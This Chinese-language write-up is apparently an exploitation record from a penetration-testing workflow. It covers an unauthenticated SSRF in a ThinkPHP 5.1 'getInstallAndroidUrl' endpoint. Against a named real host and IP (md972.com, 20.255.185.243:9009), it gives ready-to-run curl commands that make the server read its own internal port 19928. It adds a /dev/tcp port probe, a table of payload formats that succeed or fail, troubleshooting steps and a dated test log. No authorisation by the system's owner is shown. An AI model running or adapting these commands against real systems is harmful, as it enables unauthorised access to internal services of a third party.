# ThinkPHP5.1 /api/index_for_phone/getInstallAndroidUrl —— 零 token 的 url 参数直控 SSRF

## 一、前置条件 / 适用面
- 目标为 ThinkPHP 5.1 应用（本次为资金/代理后端 `proxy_api` 应用，IndexForPhone 控制器 `getInstallAndroidUrl` 方法，源码 IndexForPhone.php:555-568）。
- 入口以 `?s=/api/index_for_phone/getInstallAndroidUrl` 形式可路由（同时兼容 pathinfo 形态）。
- **Host 头必须是路由到该应用的 vhost**（本次 `md972.com`）。同 IP:PORT 上并存多个 vhost/应用，Host 写错会打到别处、得到 404 或别站内容。
- 无需任何账号 / token / Cookie / 前置会话。
- 需要能直连目标端口（本次 9009，self-signed TLS → `-k`）；本机若有 HTTP 代理必须 `--noproxy '*'`。

## 二、原理
`getInstallAndroidUrl` 取入参 `url`，未做协议/主机白名单校验即拼成请求交给 `curl_exec`，
随后 `return $contents` 把响应体原样输出。因此：
- 请求方（未认证第三方）可指定后端 PHP 进程去访问的 **host:port/path**；
- 响应体直接回吐 ⇒ 从"盲 SSRF"升级为"**可读 SSRF**"（HTTP 面只读原语）;
- 请求由目标本机发出 ⇒ 可触达**公网不可达**的本机/内网端口。

## 三、复现步骤（真实可用，替换 HOST/IP/PORT）
```bash
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"
H="<目标vhost>"; IP="<源站IP>"; P="<端口>"

# ① 基线：确认方法体走到 curl_exec 且 url 直控
curl -sk --noproxy '*' -g -A "$UA" --resolve $H:$P:$IP \
  "https://$H:$P/?s=/api/index_for_phone/getInstallAndroidUrl&url=1" \
  -o t0.body -w '%{http_code} %{size_download}\n'
# 期望：500 / ~27KB / <h1>variable type error： boolean</h1>
#   （url=1 使 curl 返回 false，被框架转成类型错误页 ⇒ 参数确实直达 curl）

# ② 主测：读本机后端端口（本次 19928 = 反代/业务后端）
curl -sk --noproxy '*' -g -A "$UA" --resolve $H:$P:$IP \
  "https://$H:$P/?s=/api/index_for_phone/getInstallAndroidUrl&url=localhost:19928/actForPhone/getVersion" \
  -o t2.body -w '%{http_code} %{size_download}\n'
# 期望：200 / 201B / {"status":"000","client_version":{"android":"<apk url>","ios":"<tf url>","ios_tf":"<tf url>"}}

# ③ 同构对照（排除外层伪造）：直接访问同一业务端点，响应族应一致
curl -sk --noproxy '*' -A "$UA" --resolve $H:$P:$IP "https://$H:$P/actForPhone/getVersion" -o ctl.body -w '%{http_code} %{size_download}\n'

# ④ 反证：该端口对外不可达（证明是"新增访问面"而不是转发已有公开流量）
curl -sk --noproxy '*' --max-time 6 "http://$IP:19928/" -w 'code=%{http_code}\n'          # 期望 000
(exec 3<>/dev/tcp/$IP/19928) 2>/dev/null && echo open || echo timeout                      # 期望 timeout

# ⑤ 边界（如实记录，不要当失败）：内层业务 token 门照常生效
curl -sk --noproxy '*' -g --resolve $H:$P:$IP \
  "https://$H:$P/?s=/api/index_for_phone/getInstallAndroidUrl&url=localhost:19928/actForPhone/myOrder?token=x"
# 期望：200 / 60B / {"status":"_4001","message":"登录失效,请重新登录!"}
```

## 四、判据
- **成立**：② 返回 200 且体积/内容与 ③ 的直接访问响应同构（本次同为 201B、`status:"000"`、同一 client_version 结构），
  同时 ④ 显示该端口对外超时 ⇒ 后端确有本机服务，且只有经此参数字段可达。
- **不是盲打**：响应体是内层真实业务数据（JSON），不是错误页/空体，可据此断言"读到"而非"发出"。
- **基线必须做**：`url=1` 的 500 类型错误页是"参数直达 sink"的证据；只凭 200 也可能是前端静态返回。
- **边界**：内层应用层鉴权（token 门）不因此失效，`_4001` 60B 是正常结果；本漏洞给的是**网络可达性**，不是**授权豁免**。

## 五、形态约束（本条最关键的坑，历史上就在这卡住）
| url 取值 | 结果 | 原因 |
|---|---|---|
| `1` / `x` | 500 variable type error | 非 URL，curl 返回 false |
| `127.0.0.1:19928/actForPhone/getVersion` | 500 variable type error | **libcurl 不接受 schemeless 的纯 IP 字面量 host:port** |
| `127.0.0.1:9009/...` | 500 同上 | 同上（与端口无关） |
| `http://evil.com` | 500 variable type error | 带 scheme 时方法内拼接逻辑不成立 |
| `0:19928/` | 200 / 0B | 请求已发出（0 → 0.0.0.0），目标端口回空体 |
| **`localhost:19928/...`** | **200 / 201B 业务 JSON** | schemeless + 非纯 IP 主机名 ⇒ 走 DNS 解析后才 connect，唯一成功形态 |
| `<内网域名>:<port>/...` | 通常同样成功 | 同上，DNS 可解析即可 |

本机 libcurl 语义对照（复现阶段自测用）：`//127.0.0.1:9009/x` → "URL rejected: No host part in the URL"；
`127.0.0.1:19928/` → 自动补 `http://` 后 connect；`localhost:19928/` → 先 DNS 再 connect。

## 六、边界（本轮未做的事，别夸大）
- 仅验证 **GET 读取**；无方法/头/body 控制，非完整请求伪造。
- 未做内网端口/路径批量扫描（护栏禁止），因此"内网可达面清单"未穷尽；本条只证明 `localhost:19928` 这一条实证路径。
- 未取得 19928 上任何**需鉴权**的数据，内层 token 门（`_4001`）照常生效；对 `token[0]=exp&token[1]=1` 这类表达式注入同样阴性（实测同 60B 同 md5）。
- 不能定义为 WAF 旁路：目标当前对带 `scheme://` 的请求本就不拦（`/actForPhone/getVersion?x=http://evil.com` → 200 / 201B 原业务响应），
  "绕过 WAF"的前提在当前版本不成立；历史"openresty 对 scheme:// 字面量统一 403/552B"的规则已不存在，拦截点位于 curl 执行层。

## 七、失败时的排查顺序
1. Host 头是否为目标应用 vhost（先打首页/已知接口确认响应族）。
2. 是否加了 `--resolve` 且 URL 里带端口（否则 curl 可能逃逸到真实 DNS，或落到 443/80）。
3. `url` 是否误写成纯 IP 或带 `http://`（见上表，这是最常见的两类假阴性）。
4. 基线是否 500 类型错误页；若是 404/首页 ⇒ 路由不对（`?s=` 前缀应用错/该站点无此控制器）。
5. 若返回 200 但 0B ⇒ 请求已发出、对端回空（如 `0:19928/`），换带业务路径的 URL 再试。
6. 全程 `--noproxy '*'`：本机代理会改出口并把判据彻底污染。

## 八、实测记录（2026-11-09，task#130 / finding_id=743）
- ① `url=1` → 500 / 27459B / md5 35de5e53… / variable type error： boolean
- ② `url=localhost:19928/actForPhone/getVersion` → 200 / 201B / md5 321d75ca… / `{"status":"000","client_version":{...}}`
- ③ 直接 `GET /actForPhone/getVersion` → 200 / 201B，同响应族（同构证明）
- ④ 外部 `20.255.185.243:19928`：/dev/tcp 无响应、curl http/https `--max-time 6` 全 exit=28 / code=000
- ⑤ `localhost:19928/actForPhone/myOrder?token=x` → 200 / 60B / `{"status":"_4001",...}`（内层门有效）
- ⑥ 形态矩阵：`127.0.0.1:19928/...` → 500 / 27568B；`127.0.0.1:9009/...` → 500 / 27567B；`0:19928/` → 200 / 0B
- ⑦ 推翻旧规则：`GET /actForPhone/getVersion?x=http://evil.com` 与 `?url=http://evil.com` → 均 200 / 201B（不再 403/552B）

## 九、证伪条件
若 `url=localhost:19928/actForPhone/getVersion` 重投不再返回 201B 的 `status:"000"` 业务 JSON
（改为 variable type error / 404 / 其它形状），则本条结论失效：可能已修 sink（改为白名单/删除方法）、
或 19928 后端已下线/改端口。